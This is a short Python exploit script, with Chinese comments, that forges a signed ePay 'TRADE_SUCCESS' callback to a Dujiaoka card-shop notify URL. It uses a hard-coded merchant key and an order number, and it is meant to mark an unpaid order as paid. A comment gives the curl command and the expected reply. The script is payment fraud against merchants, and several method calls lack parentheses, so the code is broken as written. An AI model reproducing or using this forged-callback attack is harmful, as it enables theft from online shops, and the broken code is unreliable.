#!/usr/bin/env python3
# 独角数卡/ePay 伪造 TRADE_SUCCESS 回调置单
import hashlib, urllib.parse, sys
site='https://target136.example.com'; key='t1tJPqHapJMbFkhbkd0b'; pid='10531'; sn='AYJYMKUNFTBRLRFB'
p={'pid':pid,'trade_no':'EPAYPROBE20261109001','out_trade_no':sn,'type':'alipay',
 'name':'商品名','money':'100.00','trade_status':'TRADE_SUCCESS'}
items=sorted((k,v) for k,v in p.items if k not in ('sign','sign_type') and v!='')
p['sign']=hashlib.md5(('&'.join(f'{k}={v}' for k,v in items)+key).encode).hexdigest
p['sign_type']='MD5'
url=f"{site}/pay/yipay/notify_url?"+urllib.parse.urlencode(p)
print("GET",url) # curl --noproxy '*' -sk "<url>" → 预期 body: success
